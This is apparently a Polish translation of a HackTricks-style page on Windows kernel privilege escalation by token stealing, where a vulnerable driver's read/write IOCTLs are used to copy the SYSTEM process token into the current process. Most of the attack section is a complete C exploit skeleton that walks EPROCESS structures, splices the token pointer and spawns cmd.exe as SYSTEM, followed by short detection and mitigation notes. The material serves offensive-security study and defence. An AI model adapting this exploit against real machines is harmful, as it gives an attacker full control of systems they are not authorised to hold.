# <span class="translation-source-anchor" id="windows-kernel-eop-token-stealing-with-arbitrary-kernel-rw"></span>Windows kernel EoP: kradzież tokena przy dowolnym odczycie/zapisie w jądrze

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Omówienie

Jeśli podatny sterownik udostępnia IOCTL, który zapewnia atakującemu możliwość dowolnego odczytu i/lub zapisu w jądrze, podniesienie uprawnień do poziomu NT AUTHORITY\SYSTEM często można osiągnąć przez kradzież tokena dostępu SYSTEM. Ta technika kopiuje wskaźnik Token z EPROCESS procesu SYSTEM do EPROCESS bieżącego procesu.<sup>[[2]](#references)</sup>

Dlaczego to działa:
- Każdy proces ma strukturę EPROCESS, która zawiera (między innymi) pole Token (w rzeczywistości EX_FAST_REF do obiektu tokena).
- Proces SYSTEM (PID 4) ma token ze wszystkimi włączonymi uprawnieniami.
- Zastąpienie EPROCESS.Token bieżącego procesu wskaźnikiem tokena SYSTEM sprawia, że bieżący proces natychmiast działa jako SYSTEM.<sup>[[1]](#references)</sup>

> Przesunięcia w EPROCESS różnią się w zależności od wersji Windows. Ustalaj je dynamicznie (symbole) lub używaj stałych specyficznych dla danej wersji. Pamiętaj też, że EPROCESS.Token ma typ EX_FAST_REF (dolne 3 bity to flagi licznika referencji).

## <span class="translation-source-anchor" id="high-level-steps"></span>Ogólne kroki

1) Znajdź bazę ntoskrnl.exe i ustal adres PsInitialSystemProcess.
   - Z poziomu trybu użytkownika użyj NtQuerySystemInformation(SystemModuleInformation) lub EnumDeviceDrivers, aby uzyskać adresy bazowe załadowanych sterowników.
   - Dodaj przesunięcie PsInitialSystemProcess (z symboli lub analizy wstecznej) do bazy jądra, aby uzyskać jego adres.
2) Odczytaj wskaźnik pod adresem PsInitialSystemProcess → to wskaźnik jądra do EPROCESS procesu SYSTEM.
3) Z EPROCESS procesu SYSTEM odczytaj przesunięcia UniqueProcessId i ActiveProcessLinks, aby przejść przez dwukierunkową listę połączoną struktur EPROCESS (ActiveProcessLinks.Flink/Blink), aż znajdziesz EPROCESS, którego UniqueProcessId jest równy GetCurrentProcessId(). Zachowaj oba wskaźniki:
   - EPROCESS_SYSTEM (dla SYSTEM)
   - EPROCESS_SELF (dla bieżącego procesu)
4) Odczytaj wartość tokena SYSTEM: Token_SYS = *(EPROCESS_SYSTEM + TokenOffset).
   - Wyzeruj dolne 3 bity: Token_SYS_masked = Token_SYS & ~0xF (zwykle ~0xF lub ~0x7, zależnie od kompilacji; w x64 używane są dolne 3 bity — maska 0xFFFFFFFFFFFFFFF8).
5) Opcja A (często stosowana): Zachowaj dolne 3 bity z bieżącego tokena i dołącz je do wskaźnika SYSTEM, aby licznik referencji osadzony we wskaźniku pozostał spójny.
   - Token_MÓJ = *(EPROCESS_SELF + TokenOffset)
   - Token_NEW = (Token_SYS_masked | (Token_ME & 0x7))
6) Zapisz Token_NEW z powrotem pod adresem (EPROCESS_SELF + TokenOffset), używając mechanizmu zapisu do jądra.
7) Bieżący proces działa teraz jako SYSTEM. Opcjonalnie uruchom nowe cmd.exe lub powershell.exe, aby to potwierdzić.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="pseudocode"></span>Pseudokod

Poniżej znajduje się szkielet wykorzystujący tylko dwa kody IOCTL z podatnego sterownika: jeden do odczytu 8 bajtów z jądra, a drugi do zapisu 8 bajtów w jądrze. Zastąp je interfejsem swojego sterownika.<sup>[[1]](#references)</sup>

```c
#include <Windows.h>
#include <Psapi.h>
#include <stdint.h>

// Device + IOCTLs are driver-specific
#define DEV_PATH   "\\\\.\\VulnDrv"
#define IOCTL_KREAD  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_KWRITE CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_BUFFERED, FILE_ANY_ACCESS)

// Version-specific (examples only – resolve per build!)
static const uint32_t Off_EPROCESS_UniquePid    = 0x448; // varies
static const uint32_t Off_EPROCESS_Token        = 0x4b8; // varies
static const uint32_t Off_EPROCESS_ActiveLinks  = 0x448 + 0x8; // often UniquePid+8, varies

BOOL kread_qword(HANDLE h, uint64_t kaddr, uint64_t *out) {
    struct { uint64_t addr; } in; struct { uint64_t val; } outb; DWORD ret;
    in.addr = kaddr; return DeviceIoControl(h, IOCTL_KREAD, &in, sizeof(in), &outb, sizeof(outb), &ret, NULL) && (*out = outb.val, TRUE);
}
BOOL kwrite_qword(HANDLE h, uint64_t kaddr, uint64_t val) {
    struct { uint64_t addr, val; } in; DWORD ret;
    in.addr = kaddr; in.val = val; return DeviceIoControl(h, IOCTL_KWRITE, &in, sizeof(in), NULL, 0, &ret, NULL);
}

// Get ntoskrnl base (one option)
uint64_t get_nt_base(void) {
    LPVOID drivers[1024]; DWORD cbNeeded;
    if (EnumDeviceDrivers(drivers, sizeof(drivers), &cbNeeded) && cbNeeded >= sizeof(LPVOID)) {
        return (uint64_t)drivers[0]; // first is typically ntoskrnl
    }
    return 0;
}

int main(void) {
    HANDLE h = CreateFileA(DEV_PATH, GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return 1;

    // 1) Resolve PsInitialSystemProcess
    uint64_t nt = get_nt_base();
    uint64_t PsInitialSystemProcess = nt + /*offset of symbol*/ 0xDEADBEEF; // resolve per build

    // 2) Read SYSTEM EPROCESS
    uint64_t EPROC_SYS; kread_qword(h, PsInitialSystemProcess, &EPROC_SYS);

    // 3) Walk ActiveProcessLinks to find current EPROCESS
    DWORD myPid = GetCurrentProcessId();
    uint64_t cur = EPROC_SYS; // list is circular
    uint64_t EPROC_ME = 0;
    do {
        uint64_t pid; kread_qword(h, cur + Off_EPROCESS_UniquePid, &pid);
        if ((DWORD)pid == myPid) { EPROC_ME = cur; break; }
        uint64_t flink; kread_qword(h, cur + Off_EPROCESS_ActiveLinks, &flink);
        cur = flink - Off_EPROCESS_ActiveLinks; // CONTAINING_RECORD
    } while (cur != EPROC_SYS);

    // 4) Read tokens
    uint64_t tok_sys, tok_me;
    kread_qword(h, EPROC_SYS + Off_EPROCESS_Token, &tok_sys);
    kread_qword(h, EPROC_ME  + Off_EPROCESS_Token, &tok_me);

    // 5) Mask EX_FAST_REF low bits and splice refcount bits
    uint64_t tok_sys_mask = tok_sys & ~0xF; // or ~0x7 on some builds
    uint64_t tok_new = tok_sys_mask | (tok_me & 0x7);

    // 6) Write back
    kwrite_qword(h, EPROC_ME + Off_EPROCESS_Token, tok_new);

    // 7) We are SYSTEM now
    system("cmd.exe");
    return 0;
}
```

Notes:
- Przesunięcia: użyj polecenia WinDbg `dt nt!_EPROCESS` z plikami PDB systemu docelowego albo modułu ładującego symbole w czasie działania, aby uzyskać prawidłowe przesunięcia. Nie wpisuj ich bezrefleksyjnie na stałe.
- Maska: w systemie x64 token jest wartością EX_FAST_REF; 3 najmłodsze bity zawierają licznik odwołań. Zachowanie oryginalnych najmłodszych bitów tokenu pozwala uniknąć natychmiastowych niespójności licznika odwołań.
- Stabilność: najlepiej podnieść uprawnienia bieżącego procesu; jeśli podniesiesz uprawnienia krótkotrwałego procesu pomocniczego, po jego zakończeniu możesz utracić uprawnienia SYSTEM.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="detection--mitigation"></span>Wykrywanie i środki zaradcze
- Ładowanie niepodpisanych lub niezaufanych sterowników innych firm, które udostępniają zaawansowane kody IOCTL, jest przyczyną źródłową problemu.
- Lista blokowanych sterowników jądra (HVCI/CI), DeviceGuard i reguły Attack Surface Reduction mogą zapobiegać ładowaniu podatnych sterowników.
- EDR może monitorować podejrzane sekwencje IOCTL służące do dowolnego odczytu/zapisu oraz podmiany tokenów.

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [HTB Reaper: wyciek przez format string + przepełnienie bufora stosu → ROP z VirtualAlloc (RCE) i kradzież tokenu jądra](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [2] [FuzzySecurity – tworzenie exploitów jądra Windows (przykłady kradzieży tokenu)](https://www.fuzzysecurity.com/tutorials/expDev/17.html)

{{#include ../../banners/hacktricks-training.md}}
